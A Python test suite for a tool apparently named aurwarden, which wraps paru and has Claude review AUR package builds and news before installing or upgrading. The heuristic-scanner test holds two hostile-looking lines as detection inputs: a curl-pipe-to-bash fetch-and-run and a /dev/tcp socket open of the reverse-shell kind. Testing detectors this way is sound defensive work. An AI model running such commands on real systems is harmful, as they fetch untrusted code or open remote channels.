#!/usr/bin/env python3
"""Tests with fake paru and claude commands. No root, no network.

Run: python3 -m unittest discover tests
"""
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import types
import unittest
from pathlib import Path

SCRIPT = Path(__file__).resolve().parent.parent / "aurwarden"


class Base(unittest.TestCase):
    def setUp(self):
        self.b = Path(tempfile.mkdtemp(prefix="aurwarden-test-"))
        self.addCleanup(shutil.rmtree, self.b, True)
        env = dict(os.environ)
        self.addCleanup(lambda: (os.environ.clear(), os.environ.update(env)))
        for k in ("DATA", "CACHE", "CONFIG"):
            os.environ[f"XDG_{k}_HOME"] = str(self.b / k.lower())
        for k in ("AURWARDEN_CONFIRM", "AURWARDEN_MODEL", "AURWARDEN_DRYRUN", "CLAUDE_CODE_OAUTH_TOKEN"):
            os.environ.pop(k, None)

    def load(self, lang="en"):
        os.environ["AURWARDEN_LANG"] = lang
        m = types.ModuleType("aurwarden")
        m.__file__ = str(SCRIPT)
        exec(compile(SCRIPT.read_text(), str(SCRIPT), "exec"), m.__dict__)
        m.aur_info = lambda names: {}
        m.say = lambda *a: None
        m.ask = lambda prompt: ""
        return m


class Decision(Base):
    def decide(self, m, verdict, answer="", heuristic=()):
        m.ask = lambda prompt: answer
        state = {}
        rep = {"pkgbase": "foo", "heuristic": list(heuristic), "date": "x", "commit": "c",
               "claude": {"verdict": verdict, "risk_score": 50, "summary": "", "findings": []}}
        return m.decide(rep, state), bool(state)

    def test_all(self):
        high = [{"severity": "high", "file": "x", "line": 1, "description": "d", "code": ""}]
        for lang in ("en", "de"):
            m = self.load(lang)
            self.assertEqual(self.decide(m, "safe"), (True, True))
            self.assertEqual(self.decide(m, "safe", heuristic=high), (False, False))
            self.assertEqual(self.decide(m, "suspicious"), (False, False))
            self.assertEqual(self.decide(m, "suspicious", "y"), (True, True))
            self.assertEqual(self.decide(m, "error"), (False, False))
            self.assertEqual(self.decide(m, "error", "j"), (True, False))  # never stored as approved
            self.assertEqual(self.decide(m, "malicious", "y"), (False, False))
            self.assertEqual(self.decide(m, "malicious", "foo"), (True, True))
            os.environ["AURWARDEN_CONFIRM"] = "always"
            self.assertEqual(self.decide(m, "safe"), (False, False))
            del os.environ["AURWARDEN_CONFIRM"]


class Hook(Base):
    def review(self, m, verdict):
        d = self.b / "review" / "foo"
        d.mkdir(parents=True, exist_ok=True)
        (d / "PKGBUILD").write_text("pkgname=foo\n")
        calls = []

        def claude_call(system, prompt, schema=None):
            calls.append(prompt)
            return {"verdict": verdict, "risk_score": 1, "summary": "", "findings": [], "sources": []}
        m.claude_call = claude_call
        return m.main([m.EDITOR_FLAG, str(self.b / "review")]), len(calls)

    def test_exit_code_and_stored_approval(self):
        m = self.load()
        self.assertEqual(self.review(m, "suspicious"), (1, 1))
        self.assertEqual(self.review(m, "safe"), (0, 1))
        self.assertEqual(self.review(m, "malicious"), (0, 0))  # same revision is already approved
        (self.b / "review/foo/evil.install").write_text("post_install() { :; }\n")
        self.assertEqual(self.review(m, "malicious"), (1, 1))  # changed files are reviewed again

    def test_nothing_to_review_aborts(self):
        (self.b / "empty").mkdir()
        m = self.load()
        self.assertEqual(m.main([m.EDITOR_FLAG, str(self.b / "empty")]), 1)


class Paru(Base):
    def run_cli(self, *args):
        p = self.b / "bin/paru"
        p.parent.mkdir(exist_ok=True)
        p.write_text('#!/bin/sh\necho "$@"\n')
        p.chmod(0o755)
        env = {**os.environ, "PATH": f"{p.parent}:{os.environ['PATH']}", "AURWARDEN_LANG": "en"}
        return subprocess.run([sys.executable, str(SCRIPT), *args], env=env, capture_output=True, text=True).stdout.strip()

    def test_review_cannot_be_switched_off(self):
        out = self.run_cli("-S", "x", "--noconfirm", "--skipreview", "--fm", "true", "--fmflags=x")
        self.assertEqual(out, f"--review --fm {SCRIPT} --fmflags __aurwarden_review__ -S x")

    def upgrade(self, m, evaluation, answer=""):
        now = m.dt.datetime.now(m.dt.timezone.utc)
        m.fetch_news = lambda: [{"title": "t", "link": "l", "date": now, "text": ""}]
        m.last_upgrade = lambda: now - m.dt.timedelta(days=1)
        m.evaluate_news = lambda items, st: [evaluation]
        m.ask = lambda prompt: answer
        m.shutil = types.SimpleNamespace(which=lambda name: name)
        ran = []
        m.subprocess = types.SimpleNamespace(run=lambda cmd, **k: ran.append(cmd) or types.SimpleNamespace(returncode=0))
        return m.main([]), [c[-1] for c in ran], "seen" in m.load_news_state()

    def test_news(self):
        ev = {"link": "l", "affects_system": True, "action": "before", "summary": "", "steps": ["x"]}
        self.assertEqual(self.upgrade(self.load(), ev), (1, [], False))
        self.assertEqual(self.upgrade(self.load(), ev, "y"), (0, ["-Syu"], True))
        shutil.rmtree(self.b / "data")
        self.assertEqual(self.upgrade(self.load(), {**ev, "affects_system": False, "action": "none"}), (0, ["-Syu"], True))


class Misc(Base):
    def test_heuristics(self):
        m = self.load()

        def hits(line):
            return [h["severity"] for h in m.heuristic_scan([("PKGBUILD", line, line)])]
        self.assertIn("high", hits("curl https://example.org/x | bash"))
        self.assertIn("critical", hits("exec 3<>/dev/tcp/1.2.3.4/99"))
        self.assertEqual(hits("sudo make install"), ["medium"])
        self.assertEqual(hits("depends=('sudo')"), [])

    def test_token_stays_out_of_environment(self):
        m = self.load()
        m.TOKEN_FILE.parent.mkdir(parents=True)
        m.TOKEN_FILE.write_text("dummy\n")
        self.assertEqual(m.claude_env()["CLAUDE_CODE_OAUTH_TOKEN"], "dummy")
        self.assertNotIn("CLAUDE_CODE_OAUTH_TOKEN", os.environ)

    def test_claude_answer(self):
        m = self.load()
        for out, verdict in ((json.dumps({"structured_output": {"verdict": "safe"}, "modelUsage": {"x": {}}}), "safe"),
                             (json.dumps({"is_error": True, "result": "no login"}), "error"), ("garbage", "error")):
            m.subprocess = types.SimpleNamespace(run=lambda *a, **k: types.SimpleNamespace(stdout=out, stderr=""))
            self.assertEqual(m.claude_call("s", "p")["verdict"], verdict)

    def test_help(self):
        for lang, word in (("en", "Environment"), ("de", "Umgebung")):
            m = self.load(lang)
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                self.assertEqual(m.main(["--help"]), 0)
            self.assertIn(word, out.getvalue())


if __name__ == "__main__":
    unittest.main()
